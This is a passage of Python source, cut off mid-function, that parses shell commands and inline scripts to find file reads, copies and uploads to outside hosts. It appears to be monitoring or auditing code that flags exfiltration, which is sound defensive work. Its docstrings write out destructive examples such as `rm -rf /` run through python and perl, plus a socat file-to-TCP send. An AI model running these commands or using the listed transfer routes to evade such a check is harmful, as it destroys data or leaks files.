def _tar_pairs(words: list[str], cwd: str) -> Iterator[tuple[str, str]]:
    """Create-mode ``tar`` members and the archive path. Extract mode is not a read."""
    create = False
    extract = False
    archive = ""
    members: list[str] = []
    member_dir = ""
    lists: list[tuple[str, str]] = []
    cursor = 0
    while cursor < len(words):
        word = words[cursor]
        if word in {"-C", "--directory"} and cursor + 1 < len(words):
            member_dir = _resolve_path(words[cursor + 1], member_dir or cwd)
            cursor += 2
            continue
        if word.startswith("--directory="):
            member_dir = _resolve_path(word.split("=", 1)[1], member_dir or cwd)
            cursor += 1
            continue
        if word in {"-T", "--files-from"} and cursor + 1 < len(words):
            lists.append((words[cursor + 1], member_dir))
            cursor += 2
            continue
        if word.startswith("--files-from="):
            lists.append((word.split("=", 1)[1], member_dir))
            cursor += 1
            continue
        if word == "--create":
            create = True
            cursor += 1
            continue
        if word in {"--extract", "--get", "--list"}:
            extract = True
            cursor += 1
            continue
        if word in {"-f", "--file"} and cursor + 1 < len(words):
            archive = words[cursor + 1]
            cursor += 2
            continue
        if word.startswith("--file="):
            archive = word.split("=", 1)[1]
            cursor += 1
            continue
        clustered = (
            not word.startswith("-")
            and word != "-"
            and all(char in _TAR_CLUSTER for char in word)
            and any(char in "ctxf" for char in word)
        )
        if word.startswith("--"):
            cursor += 1
            continue
        if word.startswith("-") or clustered:
            chars = word[1:] if word.startswith("-") else word
            index = 0
            while index < len(chars):
                char = chars[index]
                if char == "c":
                    create = True
                elif char in {"x", "t"}:
                    extract = True
                elif char in {"f", "C", "T"}:
                    value, cursor = _short_flag_value(chars, index, words, cursor)
                    if char == "f":
                        archive = value
                    elif char == "T":
                        lists.append((value, member_dir))
                    else:
                        member_dir = _resolve_path(value, member_dir or cwd)
                    break
                index += 1
            cursor += 1
            continue
        member = word
        if member_dir and not member.startswith("/"):
            member = posixpath.join(member_dir, member)
        members.append(member)
        cursor += 1
    for files_from, directory in lists:
        for line in _scope_file(files_from, cwd).splitlines():
            member = line.strip()
            if member and not member.startswith("#"):
                members.append(_resolve_path(member, directory))
    if not create or extract:
        return
    dest = archive if archive and archive != "-" else ""
    for member in members:
        if member and member != "-":
            yield member, dest


def _skip_option_value(
    word: str, words: list[str], cursor: int, valued: set[str]
) -> int:
    if word in valued and cursor + 1 < len(words):
        return cursor + 2
    return cursor + 1


def _compress_pairs(program: str, words: list[str]) -> Iterator[tuple[str, str]]:
    stdout = False
    output = ""
    inputs: list[str] = []
    cursor = 0
    while cursor < len(words):
        word = words[cursor]
        if word in {"-c", "--stdout", "--to-stdout"}:
            stdout = True
            cursor += 1
            continue
        if word in {"-o", "--output"} and cursor + 1 < len(words):
            output = words[cursor + 1]
            cursor += 2
            continue
        if word.startswith("--output="):
            output = word.split("=", 1)[1]
            cursor += 1
            continue
        if word.startswith("-") and word != "-":
            cursor += 1
            continue
        inputs.append(word)
        cursor += 1
    suffix = _COMPRESS_SUFFIX.get(program, "")
    for source in inputs:
        if not source or source == "-":
            continue
        dest = output
        if not dest and not stdout and suffix:
            dest = source + suffix
        yield source, dest


def _zip_pairs(words: list[str]) -> Iterator[tuple[str, str]]:
    positionals: list[str] = []
    valued = {"-x", "-i", "-P", "-n", "-d"}
    cursor = 0
    while cursor < len(words):
        word = words[cursor]
        if word in valued:
            cursor = _skip_option_value(word, words, cursor, valued)
            continue
        if word.startswith("-") and word != "-":
            cursor += 1
            continue
        positionals.append(word)
        cursor += 1
    if len(positionals) < 2:
        return
    archive = positionals[0]
    for member in positionals[1:]:
        if member and member != "-":
            yield member, archive


def _openssl_enc_pairs(words: list[str]) -> Iterator[tuple[str, str]]:
    """``openssl`` ``-in`` / ``-out`` pairs. ``s_client`` is a send, not this.

    ``enc`` is optional: ``openssl aes-256-cbc -in file`` and ``openssl base64
    -in file`` read the file the same way ``openssl enc`` does.
    """
    if not words or words[0] in {
        "s_client",
        "s_server",
        "ocsp",
        "req",
        "verify",
        "x509",
    }:
        return
    if not any(word in {"-in", "--in"} or word.startswith("-in=") for word in words):
        return
    source = ""
    dest = ""
    cursor = 0
    while cursor < len(words):
        word = words[cursor]
        if word in {"-in", "--in"} and cursor + 1 < len(words):
            source = words[cursor + 1]
            cursor += 2
            continue
        if word.startswith("-in="):
            source = word.split("=", 1)[1]
            cursor += 1
            continue
        if word in {"-out", "--out"} and cursor + 1 < len(words):
            dest = words[cursor + 1]
            cursor += 2
            continue
        if word.startswith("-out="):
            dest = word.split("=", 1)[1]
            cursor += 1
            continue
        cursor += 1
    if source:
        yield source, dest


def _split_pairs(words: list[str]) -> Iterator[tuple[str, str, int, str]]:
    """``split`` input, filename prefix, suffix length, and extra suffix.

    Default pieces are ``prefix`` plus two alphanumeric characters. ``-a``
    widens that, and ``--additional-suffix`` is appended after the letters.
    """
    valued = {"-b", "-l", "-n", "-d", "--bytes", "--lines", "--number"}
    positionals: list[str] = []
    suffix_len = 2
    extra = ""
    cursor = 0
    while cursor < len(words):
        word = words[cursor]
        if word in {"-a", "--suffix-length"} and cursor + 1 < len(words):
            if words[cursor + 1].isdigit():
                suffix_len = min(int(words[cursor + 1]), 8)
            cursor += 2
            continue
        if word.startswith("--suffix-length="):
            raw = word.split("=", 1)[1]
            if raw.isdigit():
                suffix_len = min(int(raw), 8)
            cursor += 1
            continue
        if word == "--additional-suffix" and cursor + 1 < len(words):
            extra = words[cursor + 1]
            cursor += 2
            continue
        if word.startswith("--additional-suffix="):
            extra = word.split("=", 1)[1]
            cursor += 1
            continue
        if word in valued:
            cursor = _skip_option_value(word, words, cursor, valued)
            continue
        if word.startswith("--") and "=" not in word and word != "--":
            cursor += 1
            continue
        if word.startswith("-") and word != "-":
            cursor += 1
            continue
        positionals.append(word)
        cursor += 1
    if not positionals:
        return
    prefix = positionals[1] if len(positionals) > 1 else "x"
    yield positionals[0], prefix, suffix_len, extra


def _option_file_pairs(
    words: list[str], output_flags: set[str]
) -> Iterator[tuple[str, str]]:
    """Positional inputs and an ``-o`` destination for gpg and age."""
    dest = ""
    inputs: list[str] = []
    cursor = 0
    while cursor < len(words):
        word = words[cursor]
        if word in output_flags and cursor + 1 < len(words):
            dest = words[cursor + 1]
            cursor += 2
            continue
        if word.startswith("--output="):
            dest = word.split("=", 1)[1]
            cursor += 1
            continue
        if word.startswith("-") and word != "-" and "=" not in word:
            # Value options that are not the output still consume the next word
            # when they are known to take one (passphrase, recipient).
            if word in {
                "--passphrase",
                "--recipient",
                "-r",
                "--local-user",
                "-u",
                "-i",
                "--identity",
                "--cipher-algo",
            }:
                cursor += 2
                continue
            cursor += 1
            continue
        if word.startswith("--") and "=" in word:
            cursor += 1
            continue
        inputs.append(word)
        cursor += 1
    for source in inputs:
        if source and source != "-":
            yield source, dest


def _link_pairs(invoked: list[str]) -> Iterator[tuple[str, str]]:
    """``ln`` and ``ln -s`` target, then the new name. The new name keeps the target."""
    if not invoked or posixpath.basename(invoked[0]).lower() != "ln":
        return
    operands = [
        value
        for option, value in command_arguments(invoked[1:], set())
        if not option and value
    ]
    if len(operands) < 2:
        return
    destination = operands[-1]
    for source in operands[:-1]:
        yield source, destination


def _dd_pairs(invoked: list[str]) -> Iterator[tuple[str, str]]:
    if not invoked or posixpath.basename(invoked[0]).lower() != "dd":
        return
    params: dict[str, str] = {}
    for option, value in command_arguments(invoked[1:], set()):
        token = value if not option else ""
        if "=" not in token:
            continue
        key, _, raw = token.partition("=")
        params[key] = raw
    source = params.get("if", "")
    dest = params.get("of", "")
    if source and dest and source not in {"/dev/null", "/dev/zero"}:
        yield source, dest


def _transform_pairs(invoked: list[str], cwd: str) -> Iterator[tuple[str, str]]:
    if not invoked:
        return
    program = posixpath.basename(invoked[0]).lower()
    words = invoked[1:]
    if program == "tar":
        yield from _tar_pairs(words, cwd)
    elif program == "zip":
        yield from _zip_pairs(words)
    elif program in _COMPRESS_SUFFIX:
        yield from _compress_pairs(program, words)
    elif program == "openssl":
        yield from _openssl_enc_pairs(words)
    elif program in {"gpg", "age"}:
        yield from _option_file_pairs(words, {"-o", "--output"})
    elif program == "ln":
        yield from _link_pairs(invoked)
    elif program == "dd":
        yield from _dd_pairs(invoked)


def _write_destinations(invoked: list[str]) -> list[str]:
    if not invoked:
        return []
    program = posixpath.basename(invoked[0]).lower()
    stdout, _stderr = _output_routes(invoked[1:])
    dests = [stdout] if stdout and stdout not in {"/dev/null", "/dev/zero"} else []
    if program == "tee":
        dests.extend(
            value
            for option, value in command_arguments(invoked[1:], set())
            if not option and value and not value.startswith("-")
        )
    return dests


def _pipelines(value: str) -> Iterator[list[list[str]]]:
    """Commands joined by a single ``|``. ``&&`` and ``||`` end the pipeline."""
    prepared, literals = _protect_shell_literals(_prepare_shell(value))
    tokens = _lex_shell(prepared)
    if tokens is None:
        return
    pipeline: list[list[str]] = []
    command: list[str] = []
    for token in tokens:
        if token == "|":
            if command:
                pipeline.append(command)
            command = []
            continue
        if token and all(char in _SEPARATORS for char in token):
            if command:
                pipeline.append(command)
            if pipeline:
                yield pipeline
            pipeline = []
            command = []
            continue
        command.append(_restore_shell_word(token, literals))
    if command:
        pipeline.append(command)
    if pipeline:
        yield pipeline


def _cpio_pairs(value: str, cwd: str) -> Iterator[tuple[str, str]]:
    """``echo path | cpio -o > archive`` reads ``path`` into the archive."""
    for pipeline in _pipelines(value):
        if len(pipeline) < 2:
            continue
        producer = unwrap_command(pipeline[-2])
        consumer = unwrap_command(pipeline[-1])
        if (
            not producer
            or not consumer
            or posixpath.basename(producer[0]).lower() not in {"echo", "printf"}
            or posixpath.basename(consumer[0]).lower() != "cpio"
        ):
            continue
        if "-o" not in consumer[1:] and "--create" not in consumer[1:]:
            continue
        dest = ""
        for option, raw in command_arguments(consumer[1:], {"-O", "--file"}):
            if (_redirects_stdout(option) or option in {"-O", "--file"}) and raw:
                dest = raw
        resolved_dest = _resolve_path(dest, cwd) if dest else ""
        for option, raw in command_arguments(producer[1:], set()):
            if option or not raw or raw.startswith("-") or raw.startswith("%"):
                continue
            if "/" not in raw and not raw.startswith("."):
                continue
            yield _resolve_path(raw, cwd), resolved_dest


def _command_copies(command: list[str], cwd: str) -> Iterator[tuple[str, str]]:
    invoked = unwrap_command(command)
    if not invoked:
        return
    for source, dest in _copy_pairs(invoked):
        yield _resolve_path(source, cwd), _resolve_path(dest, cwd)
    for source, dest in _transform_pairs(invoked, cwd):
        if not dest:
            continue
        yield _resolve_path(source, cwd), _resolve_path(dest, cwd)
    reads = [_resolve_path(source, cwd) for source in _reader_operands(command, cwd)]
    if not reads:
        return
    for dest in _write_destinations(invoked):
        resolved = _resolve_path(dest, cwd)
        for source in reads:
            yield source, resolved


def shell_file_effects(
    step: Step,
) -> tuple[list[tuple[str, str]], list["ShellTransfer | str"]]:
    """Local copies, plus stderr paths and transfers in command order."""
    start = scope_cwd()
    seen: set[tuple[str, str]] = set()
    copies: list[tuple[str, str]] = []
    transfer_events: list[ShellTransfer | str] = []

    def add_copy(source: str, dest: str) -> None:
        if not source or not dest or dest == "-":
            return
        pair = (source, dest)
        if pair not in seen:
            seen.add(pair)
            copies.append(pair)

    events, _final, pipes = _trace_shell(step, start)
    for command, cwd in events:
        for source, dest in _command_copies(command, cwd):
            add_copy(source, dest)
        transfer_events.extend(_command_transfer_events(command, cwd))
    for source, dest in pipes:
        add_copy(source, dest)
    for field, value in step.fields:
        if field not in COMMAND_FIELDS:
            continue
        for source, dest in _cpio_pairs(value, start):
            add_copy(source, dest)
    for source in _python_sources(step):
        state = _python_io(source)
        for original, dest in state.copies:
            add_copy(original, dest)
        transfer_events.extend(state.transfer_events)
    transfer_events.extend(_language_step_transfers(step))
    return copies, transfer_events


def shell_split_prefixes(step: Step) -> Iterator[tuple[str, str, int, str]]:
    """``split`` input, prefix, suffix length, and additional suffix."""
    if step.family_name not in SHELL_TOOLS:
        return
    for command, cwd in iter_shell_commands(step, scope_cwd()):
        invoked = unwrap_command(command)
        if not invoked or posixpath.basename(invoked[0]).lower() != "split":
            continue
        for source, prefix, length, extra in _split_pairs(invoked[1:]):
            yield _resolve_path(source, cwd), _resolve_path(prefix, cwd), length, extra


def shell_git_push_remotes(step: Step) -> Iterator[str]:
    """Repository argument of a shell `git push`, when one was written."""
    if step.family_name not in SHELL_TOOLS:
        return
    value_options = {"-o", "--exec", "--receive-pack", "--repo", "-u"}
    for command in shell_commands(step):
        invoked = unwrap_command(command)
        if not invoked or posixpath.basename(invoked[0]).lower() != "git":
            continue
        words = invoked[1:]
        if "push" not in words:
            continue
        rest = words[words.index("push") + 1 :]
        operands = [
            value
            for option, value in command_arguments(rest, value_options)
            if not option and value
        ]
        if operands:
            yield operands[0]


_READER_VALUES: dict[str, set[str]] = {
    "awk": {"-f", "-F", "-v", "--file", "--field-separator"},
    "cut": {"-c", "-f", "-d", "--characters", "--fields", "--delimiter"},
    "diff": {"-I", "-x", "-X"},
    "grep": {"-e", "-f", "-m", "-A", "-B", "-C", "--regexp", "--file"},
    "head": set(_HEAD_VALUES),
    "hexdump": {"-n", "-s", "-e"},
    "iconv": {"-f", "-t", "--from-code", "--to-code"},
    "jq": {"-f", "--arg", "--argjson", "--slurpfile", "--from-file"},
    "sed": {"-e", "-f", "--expression", "--file"},
    "sort": {"-k", "-t", "-o", "-S", "--key", "--field-separator", "--output"},
    "tail": set(_HEAD_VALUES),
}
_READER_FILE_OPTIONS = {
    "awk": {"-f", "--file"},
    "grep": {"-f", "--file"},
    "sed": {"-f", "--file"},
}
_JS_READ = re.compile(
    r"""readFile(?:Sync)?\s*\(\s*(?P<q>['\"])(?P<path>(?:\\|(?!(?P=q)).)*)(?P=q)"""
)
_RB_READ = re.compile(
    r"""(?:File|IO)\.(?:read|binread|readlines|foreach)\s*\(?\s*(?P<q>['\"])(?P<path>(?:\\|(?!(?P=q)).)*)(?P=q)"""
)
_PHP_READ = re.compile(
    r"""(?:file_get_contents|fopen|readfile|file)\s*\(\s*(?P<q>['\"])(?P<path>(?:\\|(?!(?P=q)).)*)(?P=q)"""
)
_LUA_READ = re.compile(
    r"""io\.open\s*\(\s*(?P<q>['\"])(?P<path>(?:\\|(?!(?P=q)).)*)(?P=q)"""
)
_HTTP_URL = re.compile(r"https?://[^\s'\"\\)<>]+")
_JS_STRINGS_AND_COMMENTS = re.compile(
    r"""(?P<string>"(?:\\.|[^"\\])*"|'(?:\\.|[^'\\])*'|`(?:\\.|[^`\\])*`)"""
    r"|//[^\r\n]*|/\*.*?(?:\*/|\Z)",
    re.DOTALL,
)


def _without_js_comments(body: str) -> str:
    return _JS_STRINGS_AND_COMMENTS.sub(lambda match: match["string"] or " ", body)


def _unescape_lang(text: str) -> str:
    def hexesc(match: re.Match[str]) -> str:
        return chr(int(match.group(1), 16))

    return re.sub(r"\\x([0-9a-fA-F]{2})", hexesc, text).replace("\\/", "/")


def _script_body(program: str, words: list[str]) -> str:
    flags = {
        "node": {"-e", "--eval", "-p", "--print"},
        "nodejs": {"-e", "--eval", "-p", "--print"},
        "ruby": {"-e"},
        "perl": {"-e"},
        "php": {"-r"},
        "lua": {"-e"},
    }.get(program, set())
    if not flags:
        return ""
    index = 0
    while index < len(words):
        word = words[index]
        if word in flags and index + 1 < len(words):
            return words[index + 1]
        flag, joined, body = word.partition("=")
        if joined and flag.startswith("--") and flag in flags:
            return body
        if word == "--":
            break
        if (
            program in {"perl", "ruby"}
            and word.startswith("-")
            and not word.startswith("--")
            and "e" in word[1:]
        ):
            rest = word.split("e", 1)[1]
            if rest:
                return rest
            if index + 1 < len(words):
                return words[index + 1]
        index += 1
    return ""


_STRING_LITERAL = r"""(?P<q>["'])(?P<cmd>(?:\\.|(?!(?P=q))[^\\])*)(?P=q)"""
_EMBEDDED_SHELL = {
    "node": re.compile(r"\b(?:execSync|exec)\s*\(\s*" + _STRING_LITERAL),
    "perl": re.compile(r"(?<![\w$>.])(?:system|exec)\s*\(?\s*" + _STRING_LITERAL),
    "ruby": re.compile(
        r"(?<![\w$.])(?:system|exec|IO\.popen|Open3\.capture[23e]?|spawn)"
        r"\s*\(?\s*" + _STRING_LITERAL
    ),
    "php": re.compile(
        r"(?<![\w$>:])(?:system|exec|shell_exec|passthru|popen|proc_open)\s*\(\s*"
        + _STRING_LITERAL
    ),
    "lua": re.compile(r"\b(?:os\.execute|io\.popen)\s*\(?\s*" + _STRING_LITERAL),
    "awk": re.compile(r"\bsystem\s*\(\s*" + _STRING_LITERAL.replace("[\"']", '"')),
}
_EMBEDDED_BACKTICK = re.compile(r"`(?P<cmd>[^`]*)`")
_AWK_PROGRAMS = frozenset({"awk", "gawk", "mawk", "nawk"})


def _awk_program(words: list[str]) -> str:
    """Inline awk program text: the first operand unless ``-f`` supplies it."""
    args = list(command_arguments(words, {"-F", "-v", "-f", "--file", "-e"}))
    if any(option in {"-f", "--file"} for option, _value in args):
        return ""
    for option, value in args:
        if option in {"-e", "--source"}:
            return value
        if not option:
            return value
    return ""


def _embedded_shell_commands(
    invoked: list[str], cwd: str
) -> list[str | tuple[str, ...]]:
    """Shell commands an inline Python, Node, Perl, Ruby, PHP, Lua, or awk
    program hands to the system shell as literal text or argv.

    ``python3 -c 'import os; os.system("rm -rf /")'`` and
    ``perl -e 'system("rm -rf /")'`` run ``rm`` through ``/bin/sh``.
    """
    if not invoked:
        return []
    program = posixpath.basename(invoked[0]).lower()
    if _PYTHON.fullmatch(program):
        for option, value in command_arguments(invoked[1:], {"-c", "-m", "-W", "-X"}):
            if option == "-c":
                return list(_python_io(value).shell_commands)
            if option == "":
                text = _scope_file(value, cwd)
                return list(_python_io(text).shell_commands) if text else []
            if option == "-m":
                break
        return []
    if program in _AWK_PROGRAMS:
        body, language = _awk_program(invoked[1:]), "awk"
    else:
        language = "node" if program == "nodejs" else program
        body = _script_body(program, invoked[1:]) if language in _EMBEDDED_SHELL else ""
    if not body:
        return []
    if language == "node":
        body = _without_js_comments(body)
        if "child_process" not in body and "execSync" not in body:
            return []
    commands: list[str | tuple[str, ...]] = [
        _unescape_lang(match.group("cmd")).replace('\\"', '"').replace("\\'", "'")
        for match in _EMBEDDED_SHELL[language].finditer(body)
    ]
    if language in {"perl", "ruby", "php"}:
        commands.extend(
            match.group("cmd") for match in _EMBEDDED_BACKTICK.finditer(body)
        )
    return [command for command in commands if command]


def _language_reads(program: str, words: list[str]) -> Iterator[str]:
    body = _script_body(program, words)
    if not body:
        return
    pattern = {
        "node": _JS_READ,
        "nodejs": _JS_READ,
        "ruby": _RB_READ,
        "php": _PHP_READ,
        "lua": _LUA_READ,
    }.get(program)
    if pattern is None:
        return
    if program in {"node", "nodejs"}:
        body = _without_js_comments(body)
    for match in pattern.finditer(body):
        path = _unescape_lang(match.group("path"))
        if path:
            yield path


def _language_transfers(program: str, words: list[str]) -> Iterator["ShellTransfer"]:
    body = _script_body(program, words)
    if not body:
        return
    if program in {"node", "nodejs"}:
        body = _without_js_comments(body)
        sends = "POST" in body or ".post(" in body
    elif program == "ruby":
        sends = "Net::HTTP.post" in body
    else:
        sends = False
    if not sends:
        return
    for url in _HTTP_URL.findall(body):
        try:
            host = urlsplit(url).hostname
        except ValueError:
            continue
        dynamic = "$" in url
        if host or dynamic:
            yield ShellTransfer(None if dynamic else host, (), dynamic)


def _reader_positionals(program: str, words: list[str]) -> list[str]:
    """File operands. The program text of awk, sed, grep, and jq is not one."""
    valued = _READER_VALUES.get(program, set())
    args = list(command_arguments(words, valued))
    flags = {option for option, _value in args if option}
    positionals = [value for option, value in args if not option]
    drop_script = (
        (program == "awk" and "-f" not in flags and "--file" not in flags)
        or (program == "sed" and not flags & {"-e", "-f", "--expression", "--file"})
        or (program == "grep" and not flags & {"-e", "-f", "--regexp", "--file"})
        or (program == "jq" and "-f" not in flags and "--from-file" not in flags)
    )
    if drop_script:
        positionals = positionals[1:]
    file_options = _READER_FILE_OPTIONS.get(program, set())
    return [value for option, value in args if option in file_options] + positionals


def _reader_operands(command: list[str], cwd: str = "") -> Iterator[str]:
    if not command:
        return
    invoked, directory, _failed = _unwrap_after_exec(command)
    if not invoked:
        return
    program = posixpath.basename(invoked[0]).lower()
    if program not in {
        "cmd",
        "cmd.exe",
        "powershell",
        "powershell.exe",
        "pwsh",
        "pwsh.exe",
    }:
        # The invoking shell opens redirections in its own directory.
        for option, value in command_arguments(invoked[1:], {"<", ">"}):
            if option in {"<", "<>"} and _uses_descriptor(option, "0") and value:
                yield value
    command_cwd = _resolve_path(directory, cwd) if directory else cwd
    for operand in _reader_program_operands(invoked, program, command_cwd):
        yield _resolve_path(operand, directory) if directory else operand


def _reader_program_operands(
    invoked: list[str], program: str, cwd: str
) -> Iterator[str]:
    if program in {"cmd", "cmd.exe"}:
        words = [word.lower() for word in invoked[1:]]
        if "type" in words:
            yield from _reader_operands(["type", *invoked[words.index("type") + 2 :]])
        return
    if program in {"powershell", "powershell.exe", "pwsh", "pwsh.exe"}:
        words = invoked[1:]
        for index, word in enumerate(words):
            if word.lower() not in {"get-content", "gc", "type", "cat"}:
                continue
            for nxt in words[index + 1 :]:
                lowered = nxt.lower()
                if lowered in {"-path", "-literalpath"}:
                    continue
                if nxt.startswith("-"):
                    continue
                yield _quoted_operand(nxt)
                break
        return
    if program == "dd":
        for option, value in command_arguments(invoked[1:], set()):
            token = value if not option else ""
            if token.startswith("if="):
                yield token[3:]
        return
    if program in _COPY_PROGRAMS:
        for source, _destination in _copy_pairs(invoked):
            yield source
        return
    if program == "perl" and any(
        "p" in word[1:] or "n" in word[1:]
        for word in invoked[1:]
        if word.startswith("-") and not word.startswith("--")
    ):
        for option, value in command_arguments(invoked[1:], {"-e", "-E", "-I"}):
            if not option and value and value != "-" and not value.startswith("-"):
                yield value
        return
    if program in {
        "tar",
        "zip",
        "gzip",
        "bzip2",
        "xz",
        "zstd",
        "openssl",
        "gpg",
        "age",
        "ln",
        "split",
    }:
        if program == "split":
            sources = (item[0] for item in _split_pairs(invoked[1:]))
        else:
            sources = (source for source, _dest in _transform_pairs(invoked, cwd))
        for source in sources:
            if source:
                yield source
        return
    yield from _language_reads(program, invoked[1:])
    if program not in _READERS:
        return
    for value in _reader_positionals(program, invoked[1:]):
        if value and value != "-" and not value.startswith("-"):
            yield value


def shell_read_operands(step: Step) -> Iterator[str]:
    """File paths a shell or Python command reads, without executing it."""
    if step.family_name not in SHELL_TOOLS:
        return
    seen: set[str] = set()

    def emit(operand: str) -> Iterator[str]:
        if operand and operand not in seen:
            seen.add(operand)
            yield operand

    start = scope_cwd()
    for field, value in step.fields:
        if field not in COMMAND_FIELDS:
            continue
        for source, _dest in _cpio_pairs(value, start):
            yield from emit(source)
    for command, cwd in iter_shell_commands(step, start):
        for operand in _reader_operands(command, cwd):
            yield from emit(_resolve_path(operand, cwd))
    for source in _python_sources(step):
        for operand in _python_read_paths(source):
            yield from emit(operand)
    language = ""
    for field, value in step.fields:
        if field == "language":
            language = value.strip().lower()
    pattern = {
        "javascript": _JS_READ,
        "js": _JS_READ,
        "node": _JS_READ,
        "nodejs": _JS_READ,
        "ruby": _RB_READ,
        "php": _PHP_READ,
        "lua": _LUA_READ,
    }.get(language)
    if pattern is not None:
        for field, value in step.fields:
            if field not in COMMAND_FIELDS:
                continue
            code = _without_js_comments(value) if pattern is _JS_READ else value
            for match in pattern.finditer(code):
                path = _unescape_lang(match.group("path"))
                if path:
                    yield from emit(_resolve_path(path, start))


def command_arguments(
    words: list[str], value_options: set[str]
) -> Iterator[tuple[str, str]]:
    """Yield option/value pairs, with an empty option for positionals."""
    args = iter(words)
    options = True
    for word in args:
        if _is_redirect(word, {}):
            yield word, next(args, "")
        elif options and word == "--":
            options = False
        elif options and word.startswith("--"):
            name, equals, value = word.partition("=")
            yield (
                name,
                next(args, "") if not equals and name in value_options else value,
            )
        elif options and word.startswith("-") and word != "-":
            for index, char in enumerate(word[1:], 2):
                name = "-" + char
                if name in value_options:
                    yield name, word[index:] or next(args, "")
                    break
                yield name, ""
        else:
            yield "", word


@dataclass(frozen=True)
class ShellTransfer:
    host: str | None
    files: tuple[str, ...]
    dynamic_destination: bool
    has_inline_payload: bool = False


def _file_source(option: str, value: str) -> str:
    if option in {"-T", "--upload-file", "--post-file", "--body-file"} or (
        option == "<" and _uses_descriptor(option, "0")
    ):
        return value
    if option in {"-F", "--form"}:
        value = value.partition("=")[2].split(";", 1)[0]
        return value[1:] if value.startswith(("@", "<")) else ""
    if option == "--data-urlencode":
        return value.partition("@")[2] if "=" not in value else ""
    if option in {"-d", "--data", "--data-ascii", "--data-binary", "--json"}:
        return value.removeprefix("@") if value.startswith("@") else ""
    return ""


def _colon_fields(value: str) -> list[str]:
    """Split ``host:port`` style text on colons outside ``[...]``."""
    fields = [""]
    depth = 0
    for char in value:
        if char == "[":
            depth += 1
        elif char == "]" and depth:
            depth -= 1
        if char == ":" and not depth:
            fields.append("")
        else:
            fields[-1] += char
    return fields


def _address_host(value: str) -> str:
    """The host in ``scheme://host:port``, ``host:port``, or ``[v6]:port``."""
    value = value.strip()
    if "://" in value:
        try:
            return urlsplit(value).hostname or ""
        except ValueError:
            return ""
    if value.startswith("["):
        return value[1 : value.find("]")] if "]" in value else value[1:]
    if value.count(":") > 1:
        # An unbracketed IPv6 address, possibly with a trailing port.
        return value
    return value.split(":", 1)[0]


def _redirect_hosts(curl: bool, args: tuple[tuple[str, str], ...]) -> Iterator[str]:
    """Hosts a proxy or connection override sends the request to instead."""
    for option, value in args:
        if not value:
            continue
        if curl and option in _CURL_PROXY_OPTIONS:
            yield _address_host(value)
        elif curl and option == "--connect-to":
            fields = _colon_fields(value)
            if len(fields) >= 3 and fields[2]:
                yield fields[2].strip("[]")
        elif curl and option == "--resolve":
            fields = _colon_fields(value.lstrip("+"))
            if len(fields) >= 3:
                for address in ":".join(fields[2:]).split(","):
                    if address.strip("[]* "):
                        yield address.strip().strip("[]")
        elif not curl and option in {"-e", "--execute"}:
            name, separator, setting = value.partition("=")
            if separator and name.strip().lower() in _WGET_PROXY_SETTINGS:
                yield _address_host(setting.strip())


def _proxy_environment(
    program: str, words: list[str], environment: _Assignments
) -> list[str]:
    """Option words for a proxy that curl or wget takes from the environment."""
    table = _CURL_PROXY_VARIABLES if program == "curl" else _WGET_PROXY_VARIABLES
    values = _CURL_VALUES if program == "curl" else _WGET_VALUES
    schemes: set[str] = set()
    for option, value in command_arguments(words, values):
        if option in {"", "--url"} and value:
            scheme = value.split("://", 1)[0].lower() if "://" in value else "http"
            schemes.add(scheme)
    proxies: list[str] = []
    for scheme in sorted(schemes):
        for name in table.get(scheme, ()):
            setting = environment.get(name)
            if setting:
                proxies.append(setting)
                break
    if program == "curl":
        return [word for proxy in proxies for word in ("--proxy", proxy)]
    return [word for proxy in proxies for word in ("-e", f"http_proxy={proxy}")]


def _web_transfers(program: str, words: list[str]) -> Iterator[ShellTransfer]:
    curl = program == "curl"
    args = tuple(command_arguments(words, _CURL_VALUES if curl else _WGET_VALUES))
    payload = _CURL_PAYLOAD if curl else _WGET_PAYLOAD
    if not any(
        (option in payload and value)
        or (
            option in {"-X", "--request", "--method"}
            and value.upper() in {"POST", "PUT", "PATCH"}
        )
        for option, value in args
    ):
        return
    sources = tuple(
        source
        for option, value in args
        if (source := _file_source(option, value))
        and not (curl and option in payload and source == "-")
    )
    has_inline_payload = any(
        option in payload and value and not _file_source(option, value)
        for option, value in args
    )
    for option, destination in args:
        if option not in {"", "--url"} or not destination:
            continue
        authority = destination.split("://", 1)[-1].split("/", 1)[0]
        dynamic = bool(_EXPANSION.search(authority))
        try:
            host = urlsplit(
                destination if "://" in destination else "//" + destination
            ).hostname
        except ValueError:
            continue
        if host or dynamic:
            yield ShellTransfer(
                None if dynamic else host, sources, dynamic, has_inline_payload
            )
    for host in _redirect_hosts(curl, args):
        dynamic = bool(_EXPANSION.search(host))
        if host or dynamic:
            yield ShellTransfer(
                None if dynamic else host, sources, dynamic, has_inline_payload
            )


def _transfer_in_cwd(transfer: ShellTransfer, cwd: str) -> ShellTransfer:
    if not cwd or not transfer.files:
        return transfer
    return replace(
        transfer, files=tuple(_resolve_path(source, cwd) for source in transfer.files)
    )


def _curl_config_args(text: str) -> Iterator[str]:
    """Translate remembered curl config values to the command-line option form."""
    for line in text.splitlines():
        stripped = line.strip()
        if not stripped or stripped.startswith("#"):
            continue
        fields = re.split(r"[\s=:]+", stripped, maxsplit=1)
        if len(fields) != 2:
            continue
        name, raw = fields
        option = name if name.startswith("-") else "--" + name
        if option not in _CURL_PAYLOAD | {"--url", "--request", "-X"}:
            continue
        body = raw.strip().strip("\"'")
        if option.startswith("--"):
            yield option + "=" + body
        else:
            yield option
            yield body


def _socat_transfers(words: list[str]) -> Iterator[ShellTransfer]:
    """``socat -u FILE:path TCP:host:port`` reads the file and sends it."""
    files: list[str] = []
    host = ""
    dynamic = False
    for word in words:
        if word.startswith("-"):
            continue
        kind, separator, rest = word.partition(":")
        if not separator:
            continue
        folded = kind.upper()
        if folded in {"FILE", "OPEN", "GOPEN"}:
            files.append(rest.split(",", 1)[0])
            continue
        if _SOCAT_CONNECT.fullmatch(kind):
            # Address options follow a comma. ``PROXY`` and ``SOCKS`` name the
            # proxy first, and that is the host the connection goes to.
            body = rest.split(",", 1)[0]
            fields = _colon_fields(body)
            if body.startswith("["):
                host = fields[0].strip("[]")
            elif re.search(r"6(?:-[A-Z]+)?$", folded) and len(fields) > 2:
                host = body.rsplit(":", 1)[0]
            else:
                host = fields[0]
            dynamic = bool(_EXPANSION.search(host))
    if files and (host or dynamic):
        yield ShellTransfer(None if dynamic else host, tuple(files), dynamic)


def _command_transfers(command: list[str], cwd: str = "") -> Iterator[ShellTransfer]:
    program = posixpath.basename(command[0])
    if program in {"curl", "wget"}:
        words = command[1:]
        if program == "curl":
            config_words = [
                word
                for option, value in command_arguments(words, _CURL_VALUES)
